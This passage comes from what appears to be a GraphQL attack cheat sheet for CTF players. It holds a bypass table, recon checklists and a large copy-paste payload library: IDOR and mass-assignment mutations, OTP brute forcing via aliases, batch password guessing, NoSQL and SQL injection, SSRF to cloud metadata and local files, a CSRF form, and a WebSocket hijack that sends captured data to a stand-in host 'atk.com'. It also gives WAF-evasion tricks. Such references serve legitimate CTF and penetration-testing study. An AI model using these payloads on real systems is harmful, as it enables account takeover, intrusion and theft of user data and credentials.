         For each query/mutation: think IDOR + mass-assignment (§5.4)
         ↓
         For each arg flowing to sink: inject (§6)
            - filter/sort → SQLi / NoSQLi
            - URL → SSRF
            - filename → LFI
            - template → SSTI
            - xml → XXE
            - command → cmd injection
         ↓
         Rate-limited? → alias (§8) or batch (§7) bypass
         CSRF surface? → §10
         WebSocket subscriptions? → §13 auth bypass + WS-CSRF
         File upload? → §14 + XXE/upload payloads
         Persisted queries? → §15.1 APQ bypass
         Federation? → §16
         Cache? → §11
         ↓
         Flag is usually: an admin-only field, a user's password/email, an internal service URL,
         or a side-effect (admin role granted, file written).
```

---

## 23. Defense → bypass quick map

| Defense                                          | Bypass                                                         |
|--------------------------------------------------|----------------------------------------------------------------|
| Introspection disabled                           | Suggestion oracle / type oracle / clairvoyance / subgraph SDL  |
| Persisted queries only                           | APQ "automatic" mode accepts arbitrary; or pull from JS bundle |
| Rate limit per-request                           | Aliases / batching                                              |
| `depthLimit` middleware                           | Stay under N; or smuggle through fragments                     |
| `costAnalysis` middleware                         | Use small-cost fields aliased many times                       |
| `Content-Type: application/json` only             | CSRF blocked — focus on auth bugs not CSRF                     |
| Apollo `apollo-require-preflight: true`           | CSRF blocked; pivot to GET-mode if allowed                     |
| JWT auth required                                 | Check JWT for `none` algo, weak secret, kid SQLi               |
| `graphql-armor` (block intro, depth, etc.)        | Suggestion oracle often still leaks                            |
| Field-level @auth directive                       | Server-side caching may bypass; nested-resolver may skip       |
| Subgraph gateway authz                            | Hit subgraphs directly                                          |
| Federation `_entities` authz                      | Often forgotten — try directly                                  |

---

## 24. Payload library (copy-paste)

### 24.1 Detection

```graphql
{ __typename }
{ __schema { queryType { name } } }
{ __type(name:"Query") { name } }
```

### 24.2 Full introspection

(See §3.2.)

### 24.3 Schema brute-force via type name

```graphql
{ __type(name:"User") { fields { name type { name kind } } } }
{ __type(name:"AdminUser") { fields { name } } }
{ __type(name:"Mutation") { fields { name args { name } } } }
{ __type(name:"Query") { fields { name args { name } } } }
```

### 24.4 Suggestion-oracle field probe

```graphql
{ user(id:1) { aa }  }
{ user(id:1) { ab }  }
...
```

(Use clairvoyance for at-scale.)

### 24.5 IDOR query

```graphql
{ user(id:1) { id email passwordHash role isAdmin } }
{ order(id:1) { id user { email } total } }
{ message(id:1) { content sender { email } } }
```

### 24.6 Mass-assignment mutation

```graphql
mutation {
  updateUser(input: {
    id: 1
    email: "atk@x.com"
    role: "ADMIN"
    isAdmin: true
    isVerified: true
    permissions: ["*"]
    credits: 999999
  }) { id email role isAdmin permissions credits }
}
```

### 24.7 Alias OTP brute

```graphql
mutation {
  a000000: verifyOtp(code:"000000"){success}
  a000001: verifyOtp(code:"000001"){success}
  a000002: verifyOtp(code:"000002"){success}
  ...
  a999999: verifyOtp(code:"999999"){success}
}
```

(Generate via Python — `' '.join(f'a{i:06}: verifyOtp(code:\"{i:06}\"){{success}}' for i in range(1000000))`.)

### 24.8 Batch login

```http
POST /graphql
Content-Type: application/json

[
  {"query":"mutation{login(user:\"admin\",pass:\"123456\"){token}}"},
  {"query":"mutation{login(user:\"admin\",pass:\"password\"){token}}"},
  {"query":"mutation{login(user:\"admin\",pass:\"admin\"){token}}"}
]
```

### 24.9 NoSQLi via filter arg

```graphql
{ users(filter: {password: {ne: ""}}) { id email passwordHash } }
{ users(filter: {password: {regex: "^a"}}) { id email } }
{ users(where: {$where: "this.role==='admin'"}) { id email } }
```

### 24.10 SQLi via sort arg

```graphql
{ users(sort: "id; SELECT pg_sleep(5)--") { id } }
{ users(orderBy: "(CASE WHEN (SUBSTR((SELECT password FROM users LIMIT 1),1,1)='a') THEN id ELSE name END)") { id } }
```

### 24.11 SSRF via URL arg

```graphql
mutation { fetchAvatar(url: "http://169.254.169.254/latest/meta-data/iam/security-credentials/") { url } }
mutation { importFeed(url: "file:///etc/passwd") { id } }
{ urlPreview(url: "http://localhost:8080/admin/users") { html } }
```

### 24.12 Federation subgraph SDL

```graphql
{ _service { sdl } }
{ _entities(representations: [{ __typename: "User", id: 1 }]) { ... on User { email role } } }
```

### 24.13 GET CSRF mutation

```
GET /graphql?query=mutation{deleteAccount}
```

### 24.14 Form CSRF (text/plain)

```html
<form action="https://target.com/graphql" method="POST" enctype="text/plain">
  <input name='{"query":"mutation{transferFunds(to:\"atk\",amount:9999)}","x":"' value='"}'>
</form>
<script>document.forms[0].submit()</script>
```

### 24.15 WebSocket subscription hijack

```html
<script>
const ws=new WebSocket("wss://target.com/graphql","graphql-transport-ws");
ws.onopen=()=>{
  ws.send(JSON.stringify({type:"connection_init",payload:{}}));
  ws.send(JSON.stringify({id:"1",type:"subscribe",payload:{query:"subscription{adminEvents{data}}"}}));
};
ws.onmessage=e=>fetch("http://atk.com/?d="+btoa(e.data));
</script>
```

### 24.16 Multipart upload XXE

(See §14 full request.)

### 24.17 APQ bypass

```http
POST /graphql
Content-Type: application/json

{
  "query":"mutation{deleteAllUsers}",
  "extensions":{"persistedQuery":{"version":1,"sha256Hash":"<arbitrary>"}}
}
```

### 24.18 Variables in mutation (clean format)

```graphql
mutation Login($u:String!,$p:String!) {
  login(username:$u, password:$p) { token user { id role } }
}
```

Variables: `{"u":"admin","p":"admin"}` — many WAFs miss when args come from `variables` rather than inline query.

### 24.19 Fragments to smuggle past static-analysis WAF

```graphql
fragment F on User { email role passwordHash }
{ user(id:1) { ...F } }
```

WAFs that regex `passwordHash` miss the fragment indirection.

### 24.20 GraphiQL playground walk-through

If `/graphiql` open (anonymous):
- Just paste your introspection.
- Use it as your normal client — already in scope.

### 24.21 Hasura admin secret usage

```http
POST /v1/graphql
x-hasura-admin-secret: <leaked secret>
Content-Type: application/json

{"query":"{users{id email password}}"}
```

### 24.22 WPGraphQL user enumeration

```graphql
{ users(first:100) { nodes { username email roles { nodes { name } } } } }
{ posts { nodes { author { node { username email } } } } }
```

### 24.23 Directive-spam DoS detect

```graphql
{ __typename @skip(if:false) @skip(if:false) @skip(if:false) @skip(if:false) ...×1000 }
```

(For server-fingerprint signal; don't actually DoS the CTF infra.)

---

## 25. Pre-attack recon checklist

1. **Discover endpoint** (§1).
2. **Fingerprint server** with graphw00f (§2).
3. **Test introspection** (§3.1).
4. **If on**: full introspection → SDL → voyager.
5. **If off**: clairvoyance + suggestion oracle (§4).
6. **Identify auth model**: cookie, JWT, header, none.
7. **Map every Query field**: who can call? what does it return?
8. **Map every Mutation field**: who can call? what does it write?
9. **Map every Subscription**: who can subscribe?
10. **Test rate-limit**: alias-spam 100× → counted as 1 or 100?
11. **Test batching**: array form accepted?
12. **Test CSRF surface**: GET allowed? form-encoded accepted?
13. **Test file upload**: multipart spec accepted?
14. **Test Federation**: `_service { sdl }`?
15. **Test persisted queries**: extensions object accepted?
16. **Hasura?** Check admin-secret leak.
17. **WebSocket?** Test connection_init auth.
18. **Cache?** Check `X-Cache`/`Cf-Cache-Status` on GET-mode.

---

## 26. One-request fingerprint spray

A single POST that probes most surfaces:

```json
[
  {"query":"{__typename}"},
  {"query":"{__schema{queryType{name}mutationType{name}subscriptionType{name}}}"},
  {"query":"{__type(name:\"User\"){name fields{name}}}"},
  {"query":"query @notReal { __typename }"},
  {"query":"{a:__typename b:__typename c:__typename}"},
  {"query":"{user(id:1){a}}"},
  {"query":"{_service{sdl}}"},
  {"query":"{__schema{types{name}}}", "extensions":{"persistedQuery":{"version":1,"sha256Hash":"deadbeef"}}}
]
```

Read responses + error format. You learn:
- Server impl (error format).
- Introspection on/off.
- Field-suggestion enabled (probe 6).
- Federation present (probe 7).
- Persisted-query mode (probe 8).
- Batching honoured (single request returning array).

---

## 27. Common gotchas & one-liners

- The `__typename` field is part of the GraphQL spec — always callable, never blocked. Use it as a sanity check.
- Errors typically come back as HTTP 200 with `{"errors":[...]}` — *don't* filter by HTTP status.
- `data: null` + `errors` ≠ "nothing happened" — partial execution may have committed side effects.
- Apollo's default playground is OFF in production, but `/playground` URL still routes — empty page is the tell.
- `application/graphql` (raw query body) vs `application/json` (wrapped) — try both; some servers accept only one.
- Variables ≠ inline args at the WAF layer — many WAFs only inspect the `query` string.
- Fragments smuggle field names past static regex denylists.
- `@skip(if:true)` can hide a field at runtime — useful to bypass authz that hooks on field name (the field "didn't execute").
- `@include(if:false)` same idea.
- Aliases let you call the same restricted field many times under different names; check if authz is per-name or per-resolver.
- File uploads via multipart inherit all XSS/XXE/SSRF/LFI patterns of regular uploads.
- WebSocket subscriptions don't enforce same-origin → cross-origin hijack is real.
- `_service { sdl }` is federation-specific; if it works without auth → subgraph is exposed.
- Hasura: every query starts at `query_root` not `Query` — knowing this saves time when introspection isn't available.
- gqlgen default error messages are *very* verbose — read them.
- The shortest schema-recon query is `{ __schema { types { name } } }` — first thing to try.
- `__schema` may be hidden but `__type(name:...)` may still work — test individually.
- For 2FA bypass via aliases, server-side counter increments may not increment per alias — only per HTTP request.
- Persisted-query JS bundles may contain the *query body* alongside hash → just steal the body.
- Apollo Federation gateway may forward your `Authorization` header to subgraphs, but if you reach subgraphs directly without it, they often don't check.
- Batched query order = response order; for race conditions, alias-spam in one request.
- Some servers normalize whitespace before WAF inspection but not before hashing for APQ.

---

## 28. Sources / further reading (keep offline)

- **GraphQL Spec** (graphql.org/spec) — read once cover-to-cover.
- **HackTricks /pentesting-web/graphql** — comprehensive reference.
- **PayloadsAllTheThings/GraphQL Injection** — payload library.
- **Apollo Server docs — Persisted Queries / APQ / Federation** — know what you're breaking.
- **graphw00f GitHub** + fingerprints.json.
- **clairvoyance GitHub** + wordlists.
- **InQL (Forcepoint) GitHub** — Burp extension.
- **graphql-cop GitHub** — security audit tool.
- **OWASP API Security Top 10** — BOLA/BFLA/Mass-assignment apply directly to GraphQL.
- **PortSwigger Web Security Academy — GraphQL labs** (introspection, alias, batch, recon).
- **Doyensec blog** — GraphQL security research (federation, APQ).
- **NetSPI blog** — "GraphQL Batching Attacks".
- **Nick Aleks / Dolev Farhi — "Black Hat GraphQL"** book.
- **HackerOne disclosed reports** — search "graphql": Shopify, GitLab, Stripe, Magento, Apollo.
- **Real-World CTF / DiceCTF / SekaiCTF / 0CTF** writeups for GraphQL chains.
- **PortSwigger Top 10 Web Hacking Techniques** — GraphQL appears regularly.
- **Hasura security checklist** — docs.hasura.io.
- **Apollo Federation security best practices** — apollographql.com docs.
- **graphql-armor docs** — to know what they block.

---

**Print this. Drill the §26 fingerprint spray + §22 decision tree until you can map an endpoint + dump (or reconstruct) the schema in <2 min. Hard GraphQL CTF = the same web bug you already know, behind one more layer of "graphql is special" thinking. It's just a typed RPC.**
